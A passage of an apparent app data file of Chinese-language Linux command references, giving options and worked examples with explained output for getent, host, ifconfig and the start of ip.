- `-V` / `--version`：打印版本信息、许可证与免责声明后退出。''',
    examples: '''**按域名查询主机地址并解释字段**

getent hosts 返回的结果只包含地址和规范主机名，格式紧凑，适合脚本取值。

```bash
getent hosts example.com
```

输出：

```
93.184.215.14   example.com
```

第一列是查到的 IP 地址，第二列是对应的主机名。若该主机配了多条地址或别名，会按需出现多行或在同一行列多个名字；若 nsswitch 中 hosts 配置了文件优先，则 /etc/hosts 里的静态映射会先于 DNS 结果返回。

**查询本机 localhost 的映射**

不带外部网络也能验证本地主机表是否被正确读取。

```bash
getent hosts localhost
```

输出：

```
127.0.0.1       localhost
::1             localhost ip6-localhost ip6-loopback
```

第一行是 IPv4 的回环地址 127.0.0.1，第二行是 IPv6 的回环地址 ::1，后面跟的是该地址对应的所有别名。能看到 IPv6 行说明本地主机表里配置了 IPv6 映射。

**按 IP 地址做反向查询**

给 getent hosts 一个地址，它会返回对应的主机名。

```bash
getent hosts 8.8.8.8
```

输出：

```
8.8.8.8         dns.google
```

这里第一列是给定的地址，第二列是反查得到的名字。若该地址没有配置 PTR 记录或本地映射，命令可能没有任何输出。

**查询指定用户并解释 passwd 字段**

passwd 数据库的一行包含七个用冒号分隔的字段。

```bash
getent passwd root
```

输出：

```
root:x:0:0:root:/root:/bin/bash
```

七个字段依次是：用户名 root；密码字段 x（真正的口令放在 shadow 中）；UID 为 0；GID 为 0；用户描述或全名 root；家目录 /root；登录 shell 为 /bin/bash。若某用户不允许登录，最后一个字段常是 /sbin/nologin 或 /usr/sbin/nologin。

**按 UID 查询用户名**

数字键会被当成 UID 处理，方便从权限信息反查用户。

```bash
getent passwd 1000
```

输出：

```
alice:x:1000:1000:Alice:/home/alice:/bin/bash
```

这里返回的是 UID 为 1000 的用户记录，字段含义与上例相同。

**列出全部用户**

不给键时枚举整个 passwd 数据库，按 nsswitch 配置汇总各来源的账号。

```bash
getent passwd
```

输出形如：

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
alice:x:1000:1000:Alice:/home/alice:/bin/bash
```

每行一个用户，字段依次同上。相比直接 cat /etc/passwd，这个结果还可能包含 LDAP、NIS 等网络来源的账号。

**查询指定用户组**

group 数据库的一行包含四个字段。

```bash
getent group sudo
```

输出：

```
sudo:x:27:alice,bob
```

字段依次是：组名 sudo；组密码字段 x；GID 为 27；属于该组的用户列表 alice,bob。列表为空时最后一个字段留空。

**按 GID 查询组名**

数字键被当作 GID 处理。

```bash
getent group 27
```

输出：

```
sudo:x:27:alice,bob
```

返回 GID 为 27 的组记录。

**查询服务名与端口的对应**

services 数据库记录服务占用的端口和协议。

```bash
getent services ssh
```

输出：

```
ssh             22/tcp
```

第一列是服务名，第二列是端口号与协议。

**按端口号反查服务**

给数字键会按端口号查询。

```bash
getent services 80
```

输出：

```
http            80/tcp
www             80/tcp
```

同一个端口可能对应多个服务别名，因此会输出多行。

**查询网络协议编号**

protocols 数据库记录协议名与编号。

```bash
getent protocols tcp
```

输出：

```
tcp             6
```

第一列是协议名，第二列是协议编号，这里 TCP 的编号是 6。

**查询网络名与地址**

networks 数据库记录网络名对应的网络地址。

```bash
getent networks
```

输出形如：

```
loopback        127.0.0.0
link-local      169.254.0.0
```

第一列是网络名，第二列是网络地址。

**强制只从本地文件查询用户**

用 -s files 覆盖 nsswitch 配置，只读取本地文件。

```bash
getent -s files passwd root
```

输出：

```
root:x:0:0:root:/root:/bin/bash
```

这样可以直接确认 /etc/passwd 里的内容，而不受 LDAP 等网络来源干扰；若某个账号只存在于网络服务中，这条命令就查不到它。

**对比不同来源的解析结果**

分别指定 files 和 dns，可以看出本地映射与 DNS 答案的差异。

```bash
getent -s files hosts localhost
getent -s dns hosts example.com
```

输出：

```
127.0.0.1       localhost
93.184.215.14   example.com
```

第一条只查本地文件，所以能看到 localhost 的静态映射；第二条只查 DNS，因此能拿到公网域名地址。默认情况下 getent 会按 nsswitch 的顺序自动尝试所有来源，无需手工指定。

**一次批量查询多个键**

给出多个键时，getent 会依次输出各自的匹配记录。

```bash
getent passwd root daemon bin
```

输出：

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
```

每行对应一个键的结果，键的顺序与输出顺序一致；查不到的键不会产生输出，脚本中要注意结果条数可能少于键的个数。

**使用 ahosts 一次拿到所有地址**

ahosts 会调用 getaddrinfo，把 IPv4 与 IPv6 地址都列出来。

```bash
getent ahosts example.com
```

输出形如：

```
93.184.215.14   STREAM example.com
93.184.215.14   DGRAM
93.184.215.14   RAW
2606:2800:21f:... STREAM example.com
```

每行依次是地址、套接字类型（STREAM、DGRAM、RAW）和规范的主机名；ahostsv4、ahostsv6 则分别只返回 IPv4 或 IPv6 版本的这类结果。''',
  ),
  LinuxCommand(
    name: 'host',
    category: CategoryId.network,
    function: '执行 DNS 查询并显示域名与地址之间的解析结果',
    basicUsage: '''```bash
host [-aCdlnrsTvWw] [-c 类别] [-N ndots] [-R 次数] [-t 类型] [-W 秒数] [-m 标志] [-4|-6] 名称 [服务器]
```

host 是一个轻量的 DNS 查询工具，最常做的事情是把域名翻译成 IP 地址，或者反过来把 IP 地址翻译回域名。直接输入 host 加一个域名，例如 host example.com，它会按需要自动发起 A、AAAA 和 MX 查询，把结果用一句句自然语言打印出来；如果给的是点分十进制的 IPv4 地址或冒号分隔的 IPv6 地址，它会自动改做反向查询，去找这个地址对应的主机名。输出里的每一句都对应一种记录，读起来比原始 DNS 报文直观得多。

它默认查询本机 /etc/resolv.conf 里配置的名称服务器。如果后面再跟一个参数作为服务器，例如 host example.com 8.8.8.8，就会改为向指定的服务器发问，这在验证某台服务器的数据是否已经更新时很有用。想查的记录类型可以用 -t 明确指定，比如 MX、NS、TXT、SOA、CNAME 等；不指定时它会自动挑选合适的类型。默认使用 UDP 查询，需要 TCP 时可以加 -T，想限制传输协议可以用 -4 或 -6。

host 也提供了一些偏诊断的用法。-a 相当于开启详细输出并查询 ANY 类型，能一次看到几乎所有记录；-d 和 -v 都会打印更详细的应答信息；-C 会逐台询问该域的权威服务器并比较它们持有的 SOA 记录，用来发现各服务器数据不一致的问题；-l 则对指定区域做区域传送，列出其中的 NS、PTR 和地址记录。此外还能控制超时（-W）、重试次数（-R）、递归开关（-r）、搜索域判定（-N）等。如果需要更完整、更结构化的 DNS 报文细节，通常会转而使用功能更强的查询工具，但做日常解析核对时 host 的简明输出已经足够。''',
    options: '''- `-a`：等价于同时设置 -v 和发起 ANY 类型查询。它会显示主机几乎所有可用的记录，并把应答细节也打印出来，适合想一次性看清某个域名全部信息时使用。

- `-C`：查询区域 name 的 SOA 记录，但会对该区域的所有权威名称服务器逐一发问并分别显示结果。由于 SOA 里包含序列号，这个功能常用来检查各台权威服务器的数据是否同步一致。

- `-c 类别`：指定查询类别，默认是 IN（Internet）。可以用它查询 Hesiod 或 Chaosnet 类别的资源记录。

- `-d`：开启详细输出，打印应答的完整内容。它与 -v 等价，早期版本中 -d 偏调试跟踪、-v 偏详细输出，现在两者已合并为同一行为。

- `-l`：列表模式，对指定区域执行区域传送，打印出该区域的 NS、PTR 和地址记录（A/AAAA）。与 -a 合用时则打印全部记录。注意只有被允许对该区域做传送的服务器才会返回结果。

- `-v`：开启详细输出，作用与 -d 相同。适合在结果不符合预期时查看响应细节。

- `-4`：强制只使用 IPv4 作为查询传输，避免在双栈环境里走到 IPv6 链路。

- `-6`：强制只使用 IPv6 作为查询传输，用于验证 IPv6 DNS 连通性。

- `-W 秒数`：设置等待应答的时间为指定的秒数。若设置值小于 1，则按 1 秒处理。网络较慢或服务器响应迟缓时可以适当调大。

- `-w`：让 host 几乎无限期地等待应答，直到收到回复或达到系统允许的最大整数秒。与 -W 指定具体秒数不同。

- `-R 次数`：设置查询未得到应答时的 UDP 重试次数，默认是 1。设置为 0 或负数时会回退为 1。

- `-r`：发起非递归查询，清除查询中的 RD（recursion desired）标志位。此时服务器通常只回答自己权威区内的数据或返回指向其他服务器的参考信息，用于模拟名称服务器的行为。

- `-N ndots`：设置名称中需要出现多少个点才被视为绝对名称。默认取 /etc/resolv.conf 中 ndots 的值，未配置时为 1。点数不足的名称会被当作相对名称，按 search 或 domain 指令定义的后缀去搜索。

- `-T`：查询时使用 TCP 连接而不是默认的 UDP。需要可靠传输或应答较大时可显式指定，区域传送（AXFR）会自动改用 TCP。

- `-s`：当某台服务器返回 SERVFAIL 时不再继续尝试下一台服务器，这与普通 stub 解析器的默认行为相反，便于排查特定服务器的问题。

- `-m 标志`：设置内存使用调试标志，可选 record、usage、trace，用于诊断 host 自身的内存行为，日常查询不需要。

- `-t 类型`：指定查询的资源记录类型，可以是 CNAME、NS、SOA、MX、TXT、AXFR 等任何可识别类型。不指定时 host 会自动选择：默认查 A、AAAA 和 MX，用了 -C 则查 SOA，给定 IP 地址则查 PTR。查询 IXFR 时可在类型后接 =序列号，如 -t IXFR=12345678。

- `-i`：让 IPv6 地址的反向查询使用 RFC1886 定义的 IP6.INT 域而不是默认的 IP6.ARPA。仅在需要兼容旧系统时才用。''',
    examples: '''**查询域名的地址与邮件记录**

最常用的形式。host 会自动查 A、AAAA 和 MX，并用易读的句子输出结果。

```bash
host example.com
```

输出：

```
example.com has address 93.184.215.14
example.com has IPv6 address 2606:2800:21f:cb07:6820:80da:af6b:8b2c
example.com mail is handled by 10 mail.example.com.
```

逐句解释：`has address` 对应 A 记录，给出 IPv4 地址 93.184.215.14；`has IPv6 address` 对应 AAAA 记录，给出 IPv6 地址；`mail is handled by` 对应 MX 记录，其中 10 是优先级（数值越小越优先），mail.example.com. 是邮件服务器名。若域名不存在，则会看到 Host ... not found 之类的提示。

**查询别名关系**

当查询的名称是 CNAME 时，host 会先指出别名指向谁，再给出最终地址。

```bash
host www.example.com
```

输出：

```
www.example.com is an alias for example.com.
example.com has address 93.184.215.14
example.com has IPv6 address 2606:2800:21f:cb07:6820:80da:af6b:8b2c
```

`is an alias for` 表示 CNAME 记录，说明 www.example.com 只是别名，真正的规范名称是 example.com，后面的地址属于规范名称。

**反向查询 IP 地址**

给 host 一个 IP，它会自动做 PTR 反向查询，返回主机名。

```bash
host 8.8.8.8
```

输出：

```
8.8.8.8.in-addr.arpa domain name pointer dns.google.
```

`domain name pointer` 表示 PTR 记录，把地址映射回域名；这里 8.8.8.8 对应的名字是 dns.google.。注意反向解析不一定存在，很多 IP 查不到对应主机名。

**指定查询 MX 记录**

用 -t 明确指定记录类型，只取所需信息。

```bash
host -t MX example.com
```

输出：

```
example.com mail is handled by 10 mail.example.com.
example.com mail is handled by 20 mail2.example.com.
```

多条 MX 会各占一行，按优先级配置给出；发信时优先尝试优先级数值小的服务器。

**指定查询 NS 记录**

查看域名由哪些权威服务器负责。

```bash
host -t NS example.com
```

输出：

```
example.com name server a.iana-servers.net.
example.com name server b.iana-servers.net.
```

`name server` 对应 NS 记录，列出该区的权威域名服务器。

**指定查询 TXT 记录**

TXT 常用来承载 SPF 策略或域名验证字符串。

```bash
host -t TXT example.com
```

输出：

```
example.com descriptive text "v=spf1 -all"
```

`descriptive text` 表示 TXT 记录，引号内是文本内容；这里是一条规定该域不发送邮件的 SPF 策略。

**指定查询 SOA 记录**

SOA 记录描述区域的基本属性，排障数据同步时常用。

```bash
host -t SOA example.com
```

输出：

```
example.com has SOA record a.iana-servers.net. hostmaster.iana.org. 2024010101 10800 3600 604800 86400
```

依次是主服务器、管理员邮箱、序列号、刷新时间、重试时间、过期时间和否定缓存时间，序列号用于判断区数据是否更新。

**用 -a 查看全部记录**

-a 相当于详细模式加 ANY 查询，一次列出几乎所有记录。

```bash
host -a example.com
```

输出会先显示查询与应答的头部信息，然后逐条列出 A、AAAA、NS、SOA、MX、TXT 等记录，每行带有 TTL、类别和类型等字段。由于 ANY 查询可能被服务器限制或精简，实际返回的记录条数因服务器策略而异。

**用 -v 查看详细输出**

结果异常时打开详细模式，观察应答的更多细节。

```bash
host -v example.com
```

输出比默认更完整，会包含查询类型、应答状态以及各条记录的信息，便于确认 host 实际发了什么查询、服务器回了什么。

**检查各权威服务器的 SOA 是否一致**

-C 会向区域内所有权威服务器逐一询问 SOA，用来发现数据不同步。

```bash
host -C example.com
```

输出会针对每台权威服务器给出一行 SOA 记录，比较其中的序列号即可判断它们是否持有相同版本的区数据；若某台序列号落后，说明复制可能存在问题。

**向指定服务器查询**

在域名后追加服务器地址，绕过本机默认解析器。

```bash
host example.com 8.8.8.8
```

输出与普通查询格式相同，但结果来自 8.8.8.8。若用域名作为服务器，host 会先把它解析成地址。

**强制使用 IPv4 或 IPv6 传输**

在双栈环境里限定查询协议，便于定位网络问题。

```bash
host -4 example.com
host -6 example.com
```

前者只经 IPv4 查询，后者只经 IPv6 查询；若其中一条失败而另一条成功，说明对应协议的 DNS 连通性有问题。

**设置等待时间与重试次数**

网络较慢或服务器响应不稳定时，可以放宽超时并增加重试。

```bash
host -W 5 -R 3 example.com
```

-W 5 把等待时间设为 5 秒，-R 3 把重试次数设为 3；默认等待时间由系统决定、重试次数默认为 1。

**使用 TCP 查询**

需要可靠传输或观察 TCP 上的 DNS 行为时用 -T。

```bash
host -T example.com
```

输出格式不变，但查询通过 TCP 连接完成；当应答较大或服务器要求时使用。

**使用非递归查询**

-r 清除递归标志，观察服务器只回答本区数据的情形。

```bash
host -r example.com
```

输出可能是权威答案，也可能是若干 `name server` 参考信息而非最终地址，取决于被查询服务器是否对该域权威。

**控制搜索域判定**

-N 决定名称是否被视为绝对名称，影响是否套用搜索后缀。

```bash
host -N 2 example.com
```

这里要求名称中至少有两个点才当作绝对名称；点数不足时会按 /etc/resolv.conf 的 search 列表补全后再查。''',
  ),
  LinuxCommand(
    name: 'ifconfig',
    category: CategoryId.network,
    function: '配置和查看网络接口参数',
    basicUsage: '''```bash
ifconfig [选项] [接口]
ifconfig [接口] [地址族] 参数...
```

ifconfig 是配置和查看网络接口的传统工具，最早的名字来自 network interface configuration。不带任何参数运行时，它会列出当前处于活动状态的接口及其详细情况，包括分配到的 IP 地址、子网掩码、广播地址、MAC 地址，以及收发数据包的各种计数。如果只想看某一个接口，在命令后面跟上接口名即可，例如 ifconfig eth0。

它的第二种用法是修改接口配置，这时在接口名后面给出具体的参数。最常见的操作是给接口设置 IP 地址和掩码，比如 ifconfig eth0 192.168.1.10 netmask 255.255.255.0，一条命令就完成了地址分配和掩码设置并顺带把接口启用。启停接口用 up 和 down，设置最大传输单元用 mtu，开关混杂模式用 promisc 和 -promisc，添加或删除地址用 add 和 del。这些参数可以组合使用，按需要拼接在接口名之后。

ifconfig 还能通过 -a 显示包括未启用在内的所有接口，通过 -s 输出类似简短统计表的列表，通过 -v 在出错时给出更详细的提示。在支持接口别名的系统上，可以用 eth0:0 这样的名字给同一块网卡绑定多个地址。

使用时要记住两点。一是修改类操作通常需要管理员权限，普通用户只能查看。二是通过 ifconfig 做的改动只作用于当前运行状态，系统重启或网络服务重启后就会丢失，永久配置要写进对应的网络配置文件。另外它显示的硬件地址受底层机制限制，通常只展示前 8 字节，对于 Infiniband 这类地址更长的设备信息不完整，查看链路层详情更适合用 ip link。''',
    options: '''命令级选项：

- `-a`：显示所有当前存在的接口，包括那些处于 down 状态、默认不会列出的接口，检查某块网卡是否存在时很有用。

- `-s`：以简短列表的形式显示接口统计，输出风格类似 netstat -i，只给出每个接口的收发包概况，适合快速浏览。

- `-v`：对某些错误条件输出更详细的信息，排障时帮助定位为什么某次配置失败。

- `interface`：指定要查看或配置的接口名，通常是驱动名加编号，例如 eth0 表示第一个以太网接口，支持别名时还能写 eth0:0 表示 eth0 的第一个别名。删除别名接口可用 ifconfig eth0:0 down。

地址族参数（放在接口名后，用于指定如何解码和显示地址）：

- `inet`：TCP/IP 协议族，也就是 IPv4，是默认的地址族。

- `inet6`：IPv6 协议族，处理 IPv6 地址时需要显式给出或由地址自动判定。

- `ax25`：AMPR 分组无线协议。

- `ddp`：AppleTalk Phase 2 协议。

- `ipx`：Novell IPX 协议。

- `netrom`：AMPR NET/ROM 协议。

接口配置参数（可用 - 前缀禁用对应特性）：

- `up`：激活接口，让它进入可用状态。给接口分配地址时会隐式地把它设为 up；在别名后加 -（如 eth0:0-）可抑制这一行为。

- `down`：停用接口，关闭对应驱动。也可用来删除别名接口，例如 ifconfig eth0:0 down。

- `arp`：在该接口上启用 ARP 协议；`-arp` 则禁用 ARP。

- `promisc`：开启混杂模式，让接口接收网络上经过的所有数据包而不只是发给本机的；`-promisc` 关闭混杂模式。抓包工具通常会自动开启它。

- `allmulti`：开启组播混杂模式，让接口接收网络上所有的组播包；`-allmulti` 关闭该模式。

- `mtu M`：把接口的最大传输单元设置为 M 字节，调整这个值会影响单次传输能承载的数据量。

- `address`：分配给该接口的 IP 地址，直接跟在接口名后即可，是设置 IPv4 地址最简洁的写法。

- `netmask addr`：设置接口的网络掩码。默认值通常按 IP 地址所属的 A、B、C 类推导，也可以指定任意掩码值。

- `broadcast [addr]`：给定地址时设置接口的广播地址；不给地址时则设置 IFF_BROADCAST 标志。`-broadcast [addr]` 用来清除该标志。

- `add addr/prefixlen`：向接口添加一个地址，prefixlen 是前缀长度，常用于给同一接口追加 IPv6 地址。

- `del addr/prefixlen`：从接口删除一个地址，写法与 add 对应。

- `dstaddr addr`：设置点对点链路远端的 IP 地址，这个关键字已废弃，应改用 pointopoint。

- `pointopoint [addr]`：启用点对点模式，表示两台机器之间的直接链路；给定地址时同时设置链路对端的协议地址。`-pointopoint [addr]` 用来清除该标志。

- `hw hwclass hwaddr`：设置接口的硬件地址，前提是驱动支持。hwclass 可以是 ether（以太网）、ax25、ARCnet、netrom，hwaddr 是可打印的硬件地址字符串。

- `multicast`：设置接口的组播标志，通常由驱动自动设置，一般无需手动干预。

- `txqueuelen length`：设置接口的发送队列长度。对低速高延迟设备可设小一些，避免大批量传输影响 telnet 这类交互流量。

- `irq I`：设置设备使用的中断线编号，并非所有设备都支持动态修改 IRQ。

- `io_addr Mem`：设置设备在 I/O 空间中的起始地址，只有少数老旧设备需要。

- `mem_start Mem`：设置设备使用的共享内存起始地址，同样只有老旧设备需要。

- `media type`：设置设备使用的物理端口或介质类型，常见值有 10base2、10baseT、AUI，auto 表示让驱动自动检测；不是所有驱动都支持。

- `tunnel ::aa.bb.cc.dd`：创建一个新的 SIT（IPv6-over-IPv4）设备，并建立到指定目标的隧道。

- `name newname`：把接口改名，前提是接口必须先处于关闭状态。''',
    examples: '''**查看所有活动接口**

不带参数直接运行，列出当前启用的接口的完整信息，这是最常用的查看方式。

```bash
ifconfig
```

输出（典型）：

```
enp0s3: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.0.2.15  netmask 255.255.255.0  broadcast 10.0.2.255
        inet6 fe80::a00:27ff:fe3c:9a1f  prefixlen 64  scopeid 0x20<link>
        ether 08:00:27:3c:9a:1f  txqueuelen 1000  (Ethernet)
        RX packets 124531  bytes 8912345 (8.4 MiB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 98712  bytes 2345678 (2.2 MiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0
        inet6 ::1  prefixlen 128  scopeid 0x10<host>
        loop  txqueuelen 1000  (Local Loopback)
        RX packets 320  bytes 24560 (23.9 KiB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 320  bytes 24560 (23.9 KiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

逐字段解释：

- `enp0s3` 是接口名，`lo` 是回环接口。
- `flags=4163<UP,BROADCAST,RUNNING,MULTICAST>` 中的 flags 是接口标志位，UP 表示接口已启用，BROADCAST 表示支持广播，RUNNING 表示接口正在运行，MULTICAST 表示支持组播；lo 上的 LOOPBACK 表示回环。
- `mtu 1500` 是最大传输单元，lo 的 65536 是回环接口特有的大数值。
- `inet 10.0.2.15` 是接口的 IPv4 地址。
- `netmask 255.255.255.0` 是子网掩码。
- `broadcast 10.0.2.255` 是广播地址。
- `inet6 fe80::...` 是 IPv6 地址，`prefixlen 64` 是它的前缀长度，`scopeid 0x20<link>` 表示作用域为链路。
- `ether 08:00:27:3c:9a:1f` 是以太网的硬件地址也就是 MAC 地址，lo 上对应显示为 loop 表示回环设备没有真实 MAC。
- `txqueuelen 1000` 是发送队列长度，`(Ethernet)` 表明接口类型是以太网。
- `RX packets 124531` 是接收的数据包总数，`bytes 8912345` 是接收的总字节数。
- `RX errors 0` 是接收时出错的包数，`dropped 0` 是被丢弃的包数，`overruns 0` 是因缓冲区溢出丢失的包数，`frame 0` 是帧格式错误的包数。
- `TX packets 98712` 是发送的数据包总数，`bytes 2345678` 是发送的总字节数。
- `TX errors 0` 是发送出错的包数，`dropped 0` 是被丢弃的发送包数，`carrier 0` 是载波错误数，`collisions 0` 是冲突次数。

持续观察 errors、dropped、collisions 是否在增长，是判断网卡或链路健康状况的常用手段。

**查看所有接口包括未启用的**

用 -a 把 down 掉的接口也列出来，确认某块网卡是否被系统识别时很有用。

```bash
ifconfig -a
```

输出除了活动接口外，还会出现处于 down 状态的接口，这些接口没有 inet 地址行，flags 中也不含 UP 和 RUNNING。

**显示简短统计列表**

-s 输出每个接口的收发包概况，比完整输出紧凑得多。

```bash
ifconfig -s
```

输出：

```
Iface      MTU    RX-OK RX-ERR RX-DRP RX-OVR    TX-OK TX-ERR TX-DRP TX-OVR Flg
enp0s3     1500   124531      0      0      0    98712      0      0      0 BMRU
lo        65536      320      0      0      0      320      0      0      0 LRU
```

各列依次是接口名、MTU、接收成功包数 RX-OK、接收错误 RX-ERR、接收丢弃 RX-DRP、接收溢出 RX-OVR、发送成功 TX-OK、发送错误 TX-ERR、发送丢弃 TX-DRP、发送溢出 TX-OVR 和标志 Flg。

**只查看某一个接口**

在命令后跟接口名，输出就只包含这块网卡，信息更聚焦。

```bash
ifconfig enp0s3
```

输出格式与不带参数时该接口的那一段完全一致，不会显示其他接口。

**停用和启用接口**

down 和 up 用来临时关闭或开启接口，效果立即生效。

```bash
sudo ifconfig enp0s3 down
sudo ifconfig enp0s3 up
```

执行后可再次用 ifconfig enp0s3 观察 flags 中 UP 和 RUNNING 标志是否消失或恢复。远程操作时误停当前使用的接口会导致连接中断，需要谨慎。

**给接口设置 IP 地址和掩码**

直接在接口名后写地址并用 netmask 指定掩码，是最常见的配置写法。

```bash
sudo ifconfig enp0s3 192.168.1.10 netmask 255.255.255.0
```

这条命令会把 enp0s3 的地址设为 192.168.1.10、掩码设为 255.255.255.0，并自动把接口启用。原来的旧地址会被这个新地址替换，而不是叠加。

**只修改子网掩码**

如果地址不变只想改掩码，可以只给 netmask 参数。

```bash
sudo ifconfig enp0s3 netmask 255.255.0.0
```

执行后用 ifconfig enp0s3 确认 netmask 字段已经更新。掩码写错会导致网络连通性异常，修改前要确认网段规划。

**设置广播地址**

用 broadcast 指定该接口使用的广播地址。

```bash
sudo ifconfig enp0s3 broadcast 192.168.1.255
```

随后查看输出中的 broadcast 字段应变成 192.168.1.255。多数情况下系统能根据地址和掩码自动推导广播地址，无需手动设置。

**修改 MTU 值**

用 mtu 调整接口的最大传输单元，隧道或特殊网络环境常需要减小它。

```bash
sudo ifconfig enp0s3 mtu 1400
```

执行后输出里的 mtu 字段变为 1400。PPPoE、VPN 等场景常把 MTU 调小以避免分片，普通以太网保持默认 1500 即可。

**开启和关闭混杂模式**

promisc 让网卡接收网络上所有数据包，抓包分析时必须开启，用完应及时关闭。

```bash
sudo ifconfig enp0s3 promisc
sudo ifconfig enp0s3 -promisc
```

开启后 flags 中出现 PROMISC 标志；-promisc 则把它关掉。混杂模式会让网卡接收大量原本不属于本机的包，增加系统负载，也可能带来安全风险，不宜长期开启。

**添加一个地址**

add 用于给接口追加地址而不覆盖已有地址，IPv6 场景中特别常用。

```bash
sudo ifconfig enp0s3 add 2001:db8::1/64
```

这条命令给 enp0s3 增加一个 IPv6 地址，原有地址保持不变。删除时用 del 加同样的地址和前缀：sudo ifconfig enp0s3 del 2001:db8::1/64。

**修改 MAC 地址**

hw ether 用来改变接口的硬件地址，前提是该网卡驱动支持修改。

```bash
sudo ifconfig enp0s3 down
sudo ifconfig enp0s3 hw ether 00:11:22:33:44:55
sudo ifconfig enp0s3 up
```

修改 MAC 通常需要先把接口停用，改完再启用。执行后 ifconfig enp0s3 的 ether 字段会显示新地址。部分虚拟网卡和较老驱动不支持此操作，会报错。

**调整发送队列长度**

txqueuelen 用来改变接口的发送队列长度，低速高延迟链路调小有助于改善交互体验。

```bash
sudo ifconfig enp0s3 txqueuelen 200
```

执行后 txqueuelen 字段变为 200。普通以太网很少需要调整，主要用在拨号、ISDN 这类慢速设备上。

**使用详细输出模式**

-v 在配置出错时给出更详细的说明，帮助判断失败原因。

```bash
ifconfig -v enp0s3
```

正常情况下输出与普通查看基本一致，当接口不存在或参数有误时会附带更多诊断文字。

**创建接口别名绑定多个地址**

在支持别名的系统上，可以用接口名加冒号编号的方式给同一块网卡配第二个地址。

```bash
sudo ifconfig enp0s3:0 192.168.1.20 netmask 255.255.255.0
ifconfig enp0s3:0
```

第二条命令能看到别名的配置信息。要删除别名用 sudo ifconfig enp0s3:0 down；注意删除某个接口的第一个主地址时，同一网段下的所有别名也会被一起删除。

**注意配置的临时性**

ifconfig 的所有修改都只在当前运行内核中有效，不会写入磁盘。

```bash
sudo ifconfig enp0s3 192.168.1.10 netmask 255.255.255.0
sudo systemctl restart NetworkManager
ifconfig enp0s3
```

重启网络服务后再查看，之前手工设置的地址就会被配置文件中的设置覆盖或消失。要永久生效，必须修改 /etc/network/interfaces、NetworkManager 连接或其他发行版提供的持久化配置。

需要补充的是，ifconfig 属于较早一代的网络工具集，现代的 ip 命令已经能完成它的全部功能并且在持续维护，官方发行版也逐渐不再默认安装它。但由于它历史悠久、语法直观，至今仍有大量运维脚本、教程和旧系统在使用，因此了解它依然很有实际价值。''',
  ),
  LinuxCommand(
    name: 'ip',
    category: CategoryId.network,
    function: '显示和操作网络接口路由表及隧道',
    basicUsage: '''```bash
ip [选项] 对象 {命令 | help}
```

ip 是 Linux 上统一管理网络的核心工具，它把过去分散在好几个程序里的功能整合到一条命令中。它的运用方式很有规律，先给出一个"对象"告诉它要操作哪一类东西，再给出"命令"告诉它要做什么。常用的对象包括 link 代表网络接口设备本身，addr 代表接口上的 IP 地址，route 代表路由表条目，neigh 代表邻居表也就是 ARP 缓存，rule 代表策略路由规则，此外还有 tunnel、tuntap、monitor 等。命令则通常是 show 或 list 用来查看，add 用来新增，del 用来删除，set 用来修改属性。对象名和命令都能缩写，比如 addr 可以简写成 a 或 address，neigh 也能写成 neighbour。

最典型的场景是查看当前网络状态。直接敲 ip addr 会列出所有接口的 IP 地址、MAC 地址和各种标志，敲 ip route 会显示内核的路由表，告诉你去往某个目标该走哪个网关、从哪个接口出去。排障时先看地址有没有拿到、接口是不是 UP、默认路由在不在，往往就能定位大部分网络问题。想让某个接口临时启用或停用，用 ip link set 接口名 up 或 down；想临时给接口加一个 IP，用 ip addr add 地址 dev 接口；想加一条静态路由，用 ip route add 目标 via 网关 dev 接口。

修改类的操作需要注意两点。一是这些改动直接作用于内核，立即生效但都是临时的，系统重启或者网络服务重启后会丢失，要永久保存必须写进发行版对应的网络配置文件或者使用 NetworkManager 之类的工具。二是增删地址和路由通常需要管理员权限，普通用户只能查看。ip 还擅长一次性批量处理，比如 ip addr flush 可以清掉某个接口上的所有地址，配合 -4 或 -6 就能只处理 IPv4 或只处理 IPv6。

查看输出时可以用一些选项改变呈现方式，让结果更易读或更便于脚本处理。-br 让地址和接口信息压缩成简短的表格，-j 把结果输出成 JSON 供程序解析，-s 追加统计信息，-n 后面跟命名空间名字可以切换到指定的网络命名空间去执行。这些选项放在对象前面，属于全局参数。''',
    options: '''全局选项（放在对象之前）：

- `-V`、`-Version`：打印 ip 工具的版本号并退出，用于确认当前安装的版本。

- `-h`、`-human`、`-human-readable`：把统计数字按人类可读的方式显示，自动带上 K、M、G 这类单位后缀，查看流量计数时更直观。

- `-b`、`-batch <文件名>`：从指定文件或标准输入读取一批命令依次执行，遇到第一条错误就停止，用于批量自动化配置。

- `-force`：配合 -b 使用，遇到错误时不中止，继续执行后续命令，但只要有命令出错，最终返回码仍不为零。

- `-s`、`-stats`、`-statistics`：输出更详细的信息，通常是统计数据或时间值；这个选项出现两次或更多时信息量进一步增加，常和 ip link、ip addr 搭配看收发包计数。

- `-d`、`-details`：输出更详细的说明，显示比默认更多的字段细节。

- `-l`、`-loops <数量>`：指定执行 ip address flush 时放弃前的最大循环次数，默认是 10，设为 0 表示一直循环直到地址全部清除。

- `-f`、`-family <协议族>`：指定要使用的协议族，取值可以是 inet、inet6、bridge、mpls 或 link；不指定时 ip 会根据其他参数推断，推断不出来就回退到默认值。link 是特殊值，表示不涉及网络协议。

- `-4`：`-family inet` 的简写，只处理 IPv4 相关对象。

- `-6`：`-family inet6` 的简写，只处理 IPv6 相关对象。

- `-B`：`-family bridge` 的简写，处理桥接相关对象。

- `-M`：`-family mpls` 的简写，处理 MPLS 相关对象。

- `-0`：`-family link` 的简写，表示不涉及网络协议。

- `-o`、`-oneline`：把每条记录压缩输出到单独一行，用反斜杠代替换行符，方便用 wc 统计行数或用 grep 过滤。

- `-r`、`-resolve`：用系统的名称解析服务把主机地址反查成域名显示，可能因为 DNS 查询而变慢。

- `-n`、`-netns <名称>`：切换到指定的网络命名空间去执行命令，本质上是 `ip netns exec 名称 ip ...` 的简化写法。注意这里的 -n 是命名空间，不是数字化的意思。

- `-N`、`-Numeric`：直接打印协议、作用域、dsfield 等的数字值，而不是转换成易读的名字。

